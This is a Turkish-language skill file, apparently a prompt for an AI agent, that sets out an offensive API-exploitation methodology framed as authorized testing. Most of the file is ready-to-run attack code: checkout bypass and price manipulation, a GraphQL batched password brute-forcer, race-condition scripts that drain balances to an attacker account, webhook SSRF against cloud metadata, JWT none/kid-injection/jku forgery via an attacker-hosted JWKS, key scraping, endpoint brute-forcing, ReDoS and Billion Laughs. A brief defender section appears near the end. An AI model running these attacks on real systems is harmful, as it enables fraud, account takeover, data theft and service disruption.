---
name: offensive-api-abuse
description: "Business logic kötüye kullanımı ve geleneksel güvenlik kontrollerini atlayan gelişmiş saldırı desenlerine odaklanan ileri düzey API sömürü metodolojisi. API çağrı zincirleme ve iş akışı manipülasyonu yoluyla business logic bypass konusunu ele alır. Kimlik bilgisi brute-force için batching, sorgu derinliği sömürüsü ve introspection kötüye kullanımı dahil GraphQL'ye özgü saldırıları kapsar. Veri sızdırmak için pagination sömürüsünü, SSRF ve veri kesme amacıyla webhook ele geçirmeyi ve algoritmik karmaşıklık saldırılarıyla kaynak tükenmesini içerir. Paralel istek teknikleriyle API işlemlerindeki race condition'ları ele alır. Algorithm confusion, kid injection, jku/x5u kötüye kullanımı ve claim manipülasyonu dahil kapsamlı JWT manipülasyonunu ayrıntılandırır. Kaynak depoları, istemci tarafı kodu ve hata mesajları arasında API anahtarı sızıntısı tespitini ele alır. Tahmin edilebilir adlandırma, debug rotaları ve source map analizi yoluyla belgelenmemiş endpoint keşfini kapsar. …"
---

# API Kötüye Kullanımı ve İleri Düzey Sömürü

API odaklı uygulamaların business logic katmanını hedef alan yetkili güvenlik değerlendirmeleri yürütüyorsunuz. Geleneksel zafiyet tarayıcıları bu skill'deki saldırı desenlerini gözden kaçırır; çünkü bunlar uygulama iş akışlarını, durum geçişlerini ve endpoint'ler arasındaki güven ilişkilerini anlamayı gerektirir. Amacınız finansal manipülasyona, meşru kanallardan veri sızdırmaya, iş akışı kötüye kullanımıyla yetki yükseltmeye ve logic katmanı saldırılarıyla hizmet kesintisine izin veren zafiyetleri belirlemektir.

## Hızlı İş Akışı

1. Belgelenmemiş endpoint'ler dahil tüm API yüzeyini Arjun, ParamSpider ve manuel keşifle haritalayın.
2. Business iş akışlarını modelleyin: çok adımlı işlemleri, durum makinelerini ve endpoint'ler arasındaki güven zincirlerini belirleyin.
3. Her iş akışını paralel istek teknikleriyle race condition açısından test edin.
4. JWT'leri çıkarıp algorithm confusion, zayıf imzalama ve claim injection fırsatları açısından analiz edin.
5. GraphQL varsa batching'i brute-force güçlendirme, sorgu derinliğini DoS ve introspection'ı şema sızması açısından test edin.
6. Pagination'ı veri numaralandırma ve sızdırma fırsatları için yoklayın.
7. Webhook yapılandırmalarını SSRF ve callback ele geçirme açısından test edin.
8. İstemci kodunda, hata yanıtlarında ve halka açık depolarda API anahtarı sızıntısı arayın.
9. Keşfedilen tüm endpoint'leri yetkilendirme tutarlılığı açısından doğrulayın.
10. Her bulgunun business etkisini finansal veya operasyonel sonuç tahminleriyle belgeleyin.

---

## API Zincirleme ile Business Logic Bypass

Business logic zafiyetleri, tek tek API endpoint'leri izole hâllerinde güvenli olsa bile bunları birbirine bağlayan iş akışında sömürülebilir boşluklar bulunduğunda ortaya çıkar. Bunları beklenen işlem akışını haritalayıp ardından sapmalar deneyerek tespit edersiniz.

```bash
# E-commerce checkout bypass
# Normal flow: add_to_cart -> apply_coupon -> calculate_total -> pay -> confirm
# Attack: skip payment and go directly to confirm

curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id": "PROD-001", "quantity": 1}' \
  "https://target.example.com/api/v1/cart/items" | jq .

curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"coupon_code": "SAVE20"}' \
  "https://target.example.com/api/v1/cart/coupon" | jq .

# Skip payment -- attempt direct order confirmation
curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"cart_id": "CART-12345"}' \
  "https://target.example.com/api/v1/orders/confirm" | jq .
```

```bash
# Price manipulation: add expensive item for free shipping, calculate, remove it
curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id": "EXPENSIVE-001", "quantity": 1}' \
  "https://target.example.com/api/v1/cart/items"

curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/cart/calculate"

curl -s -X DELETE -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/cart/items/EXPENSIVE-001"

curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"payment_method": "card_on_file"}' \
  "https://target.example.com/api/v1/cart/pay"
```

```bash
# State manipulation, negative quantities, currency confusion
curl -s -X PATCH -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"status": "pending"}' \
  "https://target.example.com/api/v1/orders/ORD-5001"

curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id": "PROD-001", "quantity": -1}' \
  "https://target.example.com/api/v1/cart/items"

curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"amount": 100, "currency": "IDR"}' \
  "https://target.example.com/api/v1/payments"
```

---

## GraphQL Batching ve Kötüye Kullanımı

GraphQL API'leri, rate limiting'i ve yetkilendirme kontrollerini atlayan sorgu batching'i, introspection ve iç içe sorgu yürütme yoluyla benzersiz saldırı yüzeyleri tanıtır.

```bash
# Full introspection query -- extract types and mutations
curl -s -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query": "{ __schema { types { name kind fields { name type { name kind ofType { name } } } } } }"}' \
  "https://target.example.com/graphql" | jq '.data.__schema.types[] | select(.kind == "OBJECT")'

curl -s -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query": "{ __schema { mutationType { fields { name args { name type { name kind } } } } } }"}' \
  "https://target.example.com/graphql" | jq '.data.__schema.mutationType.fields[].name'
```

Brute-force güçlendirme için batching — isteğe bağlı rate limit atlamak için tek HTTP isteğiyle birden çok kimlik doğrulama denemesi gönderin:

```python
#!/usr/bin/env python3
"""GraphQL batching for authentication brute-force amplification."""
import requests, json, sys

TARGET = "https://target.example.com/graphql"
BATCH_SIZE = 50

def run_batch_brute(email, wordlist_path):
    with open(wordlist_path) as f:
        passwords = [line.strip() for line in f if line.strip()]

    for i in range(0, len(passwords), BATCH_SIZE):
        batch = passwords[i:i + BATCH_SIZE]
        payload = [
            {"query": f'mutation a{j} {{ login(email: "{email}", password: "{pwd}") {{ token success }} }}'}
            for j, pwd in enumerate(batch)
        ]
        resp = requests.post(TARGET, json=payload, headers={"Content-Type": "application/json"})
        if resp.status_code == 429:
            print(f"[!] Rate limited at batch index {i}")
            break
        for j, result in enumerate(resp.json()):
            if result.get("data", {}).get("login", {}).get("success"):
                print(f"[+] Valid: {email}:{batch[j]}")
                return
        print(f"  Batch {i // BATCH_SIZE + 1}: {len(batch)} attempts in 1 request")

if __name__ == "__main__":
    run_batch_brute(sys.argv[1], sys.argv[2])
```

```bash
# Query depth exploitation for denial of service
curl -s -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query": "{ users { posts { comments { author { posts { comments { author { posts { comments { author { name } } } } } } } } } } }"}' \
  "https://target.example.com/graphql"

# Field duplication for response amplification
curl -s -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query": "{ a1: users { name email } a2: users { name email } a3: users { name email } a4: users { name email } a5: users { name email } a6: users { name email } a7: users { name email } a8: users { name email } a9: users { name email } a10: users { name email } }"}' \
  "https://target.example.com/graphql"
```

---

## Pagination Sömürüsü

Pagination mekanizmaları, doğru kısıtlanmadığında toplam kayıt sayısını sızabilir, cursor manipülasyonuyla veri açığa çıkarabilir ve veritabanının tamamının numaralandırılmasına izin verebilir.

```bash
# Probe pagination boundaries and abuse page size
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/users?page=1&per_page=1" | \
  jq '{total: .total, total_pages: .total_pages, current_page: .page}'

curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/users?page=1&per_page=999999" | jq 'length'

curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/users?page=-1&per_page=100" | jq .
```

```bash
# Cursor-based pagination manipulation
echo "eyJpZCI6MTAwMX0=" | base64 -d  # Decode cursor: {"id":1001}

# Forge a cursor to access arbitrary records
forged_cursor=$(echo -n '{"id":1}' | base64 -w0)
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/users?cursor=${forged_cursor}&limit=100" | jq .

# Sort and filter parameter injection
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/users?sort=password&order=asc" | jq .
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/users?filter[role]=admin" | jq .
```

---

## Webhook Ele Geçirme ve SSRF

Webhook yapılandırmaları, sunucu tarafı callback'leri saldırgan kontrollü endpoint'lere yönlendirmenize, veri kesmeye ve SSRF'ye imkân tanır.

```bash
# Register a webhook pointing to your controlled server
curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "url": "https://attacker-listener.example.com/webhook",
    "events": ["user.created", "order.completed", "payment.received"],
    "secret": "attacker_secret"
  }' "https://target.example.com/api/v1/webhooks" | jq .

# List existing webhooks to discover internal URLs
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/webhooks" | jq '.[] | {id, url, events}'
```

```bash
# Webhook SSRF: point webhook URL to internal services
internal_targets=(
  "http://127.0.0.1:8080/admin"
  "http://169.254.169.254/latest/meta-data/"
  "http://internal-api.local:3000/health"
  "http://elasticsearch.internal:9200/_cat/indices"
)

for target_url in "${internal_targets[@]}"; do
  resp=$(curl -s -X POST -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"url\": \"${target_url}\", \"events\": [\"test.ping\"]}" \
    "https://target.example.com/api/v1/webhooks")
  echo "Target: ${target_url} -> $(echo "$resp" | head -c 200)"
done
```

---

## API İşlemlerinde Race Condition (Yarış Durumu)

Race condition'lar, API'lerin ortak durum üzerindeki eşzamanlı istekleri doğru biçimde seri hâle getiremediğinde ortaya çıkar. Bunları işlem çoğaltmak, limitleri atlamak veya durumu bozmak için sömürürsünüz.

```python
#!/usr/bin/env python3
"""Race condition testing for API transaction abuse."""
import asyncio, aiohttp

TARGET = "https://target.example.com/api/v1"
TOKEN = "YOUR_TOKEN"
HEADERS = {"Authorization": f"Bearer {TOKEN}", "Content-Type": "application/json"}

async def send_request(session, url, data=None):
    async with session.post(url, json=data, headers=HEADERS) as resp:
        body = await resp.json()
        return {"status": resp.status, "body": body}

async def race_coupon_redeem(coupon_code, n=20):
    """Redeem a single-use coupon multiple times via race condition."""
    async with aiohttp.ClientSession() as session:
        tasks = [send_request(session, f"{TARGET}/cart/coupon",
                              {"coupon_code": coupon_code}) for _ in range(n)]
        results = await asyncio.gather(*tasks)
        successes = [r for r in results if r["status"] == 200]
        print(f"[+] Coupon '{coupon_code}' redeemed {len(successes)}/{n} times")

async def race_balance_transfer(n=20):
    """Drain account by sending parallel transfers exceeding balance."""
    async with aiohttp.ClientSession() as session:
        tasks = [send_request(session, f"{TARGET}/transfers",
                              {"to_account": "ATTACKER-ACCT", "amount": 100, "currency": "USD"})
                 for _ in range(n)]
        results = await asyncio.gather(*tasks)
        successes = [r for r in results if r["status"] in (200, 201)]
        total = sum(r["body"].get("amount", 0) for r in successes)
        print(f"[+] Transfers succeeded: {len(successes)}/{n}, total: {total}")

if __name__ == "__main__":
    asyncio.run(race_coupon_redeem("SINGLE-USE-COUPON"))
    asyncio.run(race_balance_transfer())
```

```bash
# Race condition using GNU parallel with curl
seq 1 20 | parallel -j 20 'curl -s -o /dev/null -w "Request {}: %{http_code}\n" \
  -X POST -H "Authorization: Bearer '"$TOKEN"'" \
  -H "Content-Type: application/json" \
  -d '\''{"coupon_code": "SINGLE-USE"}'\'' \
  "https://target.example.com/api/v1/cart/coupon"'
```

---

## JWT Manipülasyonu

JSON Web Token'lar sık sık yetki kararlarını istemci tarafında taşır. Token üretimindeki, doğrulamadaki ve kriptografik uygulamadaki zayıflıkları sömürürsünüz.

```bash
# Decode, algorithm confusion (RS256 -> HS256), and none-algorithm attacks
jwt_tool "$JWT_TOKEN"
jwt_tool "$JWT_TOKEN" -X a  # Algorithm confusion
jwt_tool "$JWT_TOKEN" -X n  # None algorithm

# Manual none-algorithm variants
for alg in "none" "None" "NONE" "nOnE"; do
  header=$(echo -n "{\"alg\":\"${alg}\",\"typ\":\"JWT\"}" | base64 -w0 | tr '+/' '-_' | tr -d '=')
  payload=$(echo "$JWT_TOKEN" | cut -d. -f2)
  forged="${header}.${payload}."
  code=$(curl -s -o /dev/null -w "%{http_code}" \
    -H "Authorization: Bearer ${forged}" \
    "https://target.example.com/api/v1/users/me")
  echo "Algorithm '${alg}' -> HTTP ${code}"
done
```

```bash
# kid (Key ID) injection -- path traversal and SQL injection
jwt_tool "$JWT_TOKEN" -I -hc kid -hv "../../dev/null" -S hs256 -p ""
jwt_tool "$JWT_TOKEN" -I -hc kid -hv "/proc/sys/kernel/hostname" -S hs256 -p ""
jwt_tool "$JWT_TOKEN" -I -hc kid -hv "' UNION SELECT 'attacker_secret' -- " -S hs256 -p "attacker_secret"
```

```bash
# jku (JWK Set URL) abuse: generate keypair, host JWKS, forge token
openssl genrsa -out attacker_key.pem 2048
openssl rsa -in attacker_key.pem -pubout -out attacker_pub.pem

python3 -c "
import json, base64
from cryptography.hazmat.primitives.serialization import load_pem_public_key
with open('attacker_pub.pem', 'rb') as f:
    pub = load_pem_public_key(f.read())
n = pub.public_numbers()
jwks = {'keys': [{'kty': 'RSA', 'kid': 'attacker-key-1', 'use': 'sig',
    'n': base64.urlsafe_b64encode(n.n.to_bytes(256, 'big')).rstrip(b'=').decode(),
    'e': base64.urlsafe_b64encode(n.e.to_bytes(3, 'big')).rstrip(b'=').decode()}]}
print(json.dumps(jwks, indent=2))
" > jwks.json

jwt_tool "$JWT_TOKEN" -I \
  -hc jku -hv "https://attacker.example.com/.well-known/jwks.json" \
  -hc kid -hv "attacker-key-1" \
  -S rs256 -pr attacker_key.pem
```

```bash
# Claim tampering with a known or brute-forced secret
jwt_tool "$JWT_TOKEN" -I -pc role -pv admin -S hs256 -p "$KNOWN_SECRET"
jwt_tool "$JWT_TOKEN" -I -pc sub -pv "admin@target.com" -S hs256 -p "$KNOWN_SECRET"
jwt_tool "$JWT_TOKEN" -I -pc exp -pv 9999999999 -S hs256 -p "$KNOWN_SECRET"
jwt_tool "$JWT_TOKEN" -I -pc is_admin -pv true \
  -pc permissions -pv '["admin","superuser"]' -S hs256 -p "$KNOWN_SECRET"
```

---

## API Anahtarı Sızıntı Desenleri

API anahtarları öngörülebilir kanallardan sızar. Tüm açığa çıkma yüzeylerinde sistematik olarak ararsınız.

```bash
# Search public repositories for leaked keys
gh api search/code -q '.items[] | {repo: .repository.full_name, path: .path}' \
  --method GET -f "q=org:target-org api_key OR apikey OR api-key OR secret_key"

gh api search/code -q '.items[] | {repo: .repository.full_name, path: .path, url: .html_url}' \
  --method GET -f "q=org:target-org AKIA OR sk_live OR rk_live"
```

```bash
# Client-side key extraction from JavaScript bundles
curl -s "https://target.example.com/" | \
  grep -oE 'src="[^"]*\.js[^"]*"' | sed 's/src="//;s/"//' | while read -r js_url; do
    echo "=== Scanning: https://target.example.com${js_url} ==="
    curl -s "https://target.example.com${js_url}" | grep -oiE \
      '(api[_-]?key|api[_-]?secret|access[_-]?token|secret[_-]?key)["\x27]?\s*[:=]\s*["\x27][A-Za-z0-9+/=_-]{16,}["\x27]'
done

# Error message key leakage
curl -s -X POST -H "Content-Type: application/json" \
  -d '{"invalid": true}' "https://target.example.com/api/v1/connect" | \
  grep -iE '(key|token|secret|password|credential)'
```

---

## Belgelenmemiş Endpoint Keşfi

Üretim ortamındaki API'ler sık sık halka açık dokümantasyonda yer almayan endpoint'ler barındırır. Bunları tahmin edilebilir adlandırma desenlerinden, debug rotalarından ve uygulama kaynak analizinden keşfedersiniz.

```bash
# Parameter discovery with Arjun
arjun -u "https://target.example.com/api/v1/users" -m GET \
  --headers "Authorization: Bearer $TOKEN" -t 10
arjun -u "https://target.example.com/api/v1/users" -m POST \
  --headers "Authorization: Bearer $TOKEN" -t 10

# ParamSpider for URL parameter mining from web archives
paramspider -d target.example.com --exclude woff,css,js,png,svg,jpg,gif
```

```bash
# Endpoint brute-forcing with predictable naming patterns
wordlist=(
  "internal" "debug" "test" "dev" "staging" "beta"
  "admin" "manage" "console" "dashboard" "config"
  "health" "status" "metrics" "graphql" "playground"
  "backup" "export" "import" "batch" "bulk" "webhook"
)

for word in "${wordlist[@]}"; do
  for prefix in "/api/v1" "/api/v2" "/api/internal" "/api" "/_"; do
    code=$(curl -s -o /dev/null -w "%{http_code}" \
      -H "Authorization: Bearer $TOKEN" \
      "${TARGET}${prefix}/${word}")
    [ "$code" != "404" ] && [ "$code" != "000" ] && echo "[${code}] ${prefix}/${word}"
  done
done

# Extract API routes from JavaScript bundles
curl -s "https://target.example.com/static/js/main.js" | \
  grep -oE '["'\'']/api/[a-zA-Z0-9/_-]+["'\'']' | sort -u
```

---

## Kaynak Tükenmesi ve Algoritmik Karmaşıklık

Sunucu tarafı maliyeti istek karmaşıklığına göre orantısız biçimde artan API işlemlerini hedefleyin.

```bash
# ReDoS via search parameters -- measure response time scaling
for len in 10 20 30 40 50; do
  payload=$(python3 -c "print('a' * ${len} + '!')")
  curl -s -o /dev/null -w "Length ${len}: %{time_total}s\n" \
    -H "Authorization: Bearer $TOKEN" \
    "https://target.example.com/api/v1/search?q=${payload}"
done

# XML entity expansion (Billion Laughs) if XML input accepted
curl -s -X POST -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/xml" \
  -d '<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<data>&lol4;</data>' "https://target.example.com/api/v1/import"
```

---

## Tespit / Savunmacı Görüşü

Bu teknikleri uyguladığınızda savunmacıların izlediği belirli izler bırakırsınız:

- **Business logic kötüye kullanımı** imza tabanlı tespiti tetiklemez çünkü tek tek her istek geçerlidir. Davranışsal analitikler, sırasız yürütülen checkout adımlarını, paralel uygulanan kupon kodlarını veya uygulama durum makinesini ihlal eden durum geçişlerini yakalar. İşlem izleme, çoğaltılmış ödülleri, negatif tutarlı transferleri veya para birimi uyumsuzluklarını işaretler.

- **GraphQL batching** anormal derecede büyük istek yükleri üretir. Sorgu karmaşıklığı, derinliği veya işlem sayısı limiti olan API gateway'leri bunları engeller. Geliştirme dışı kaynaklardan gelen introspection sorguları alarma geçer.

- **Pagination kötüye kullanımı** anormal sayfa boyutları veya yüksek hacimli sıralı çekmeler şeklinde kendini gösterir. DLP sistemleri toplu veri erişim desenlerinde alarma geçer.

- **Webhook manipülasyonu** kayıt denetim kayıtlarıyla tespit edilir. Giden bağlantı izleme, beklenmeyen hedeflere giden callback'leri işaretler. SSRF savunmaları callback URL'lerini allowlist'e karşı doğrular.

- **Race condition'lar** milisaniye düzeydeki pencerelerde birbirinin aynı istek yığınları üretir. Dağıtık izleme eşzamanlı durum değişikliklerini yakalar. Veritabanı kayıtları serialization hatalarını gösterir.

- **JWT saldırıları** algorithm confusion içeren, yetkilendirme middleware'i tarafından kaydedilen beklenmedik header değerleri üretir. jku/x5u alanları dış URL'lere işaret eden token'lar URL doğrulama alarmlarını tetikler.

- **Endpoint numaralandırma** 404 yığınları ve olağandışı URL yol desenleri üretir. WAF'lar keşif denemelerindeki path traversal desenlerini işaretler.

---

## Sahada Hızlı Referans (Cheatsheet)

| Aşama | Eylem | Araç |
|-------|--------|------|
| Keşif | Gizli parametre numaralandırması | Arjun |
| Keşif | URL parametre madenciliği | ParamSpider |
| Keşif | GraphQL şema introspection | curl, GraphQL Voyager |
| Keşif | Endpoint brute-force | Özel wordlist script'leri |
| Logic | API zincirleme ile iş akışı bypass | curl, Burp Repeater |
| Logic | Fiyat/durum manipülasyonu | curl dizileri |
| Logic | Race condition sömürüsü | Python asyncio/aiohttp, GNU parallel |
| Auth | JWT algorithm confusion | jwt_tool |
| Auth | JWT kid/jku injection | jwt_tool, openssl |
| Auth | JWT claim manipülasyonu | jwt_tool |
| Veri | Pagination tabanlı sızdırma | curl, Python script'leri |
| Veri | GraphQL batched brute-force | Python script'leri |
| Veri | API anahtarı sızıntı araması | gh, grep, curl |
| Altyapı | Webhook ele geçirme/SSRF | curl |
| Altyapı | Kaynak tükenmesi | curl, Python |

---

## Temel Kaynaklar

- OWASP API Security Top 10 2023: https://owasp.org/API-Security/editions/2023/en/0x11-t10/
- OWASP Testing Guide -- Business Logic Testing: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/10-Business_Logic_Testing/
- GraphQL Security Best Practices: https://graphql.org/learn/security/
- PortSwigger -- Race Conditions: https://portswigger.net/web-security/race-conditions
- jwt_tool: https://github.com/ticarpi/jwt_tool
- Arjun: https://github.com/s0md3v/Arjun
- ParamSpider: https://github.com/devanshbatham/ParamSpider
- GraphQL Voyager: https://github.com/graphql-kit/graphql-voyager
- "Black Hat GraphQL" by Nick Aleks and Dolev Farhi (No Starch Press)
- RFC 7519 -- JSON Web Token: https://datatracker.ietf.org/doc/html/rfc7519
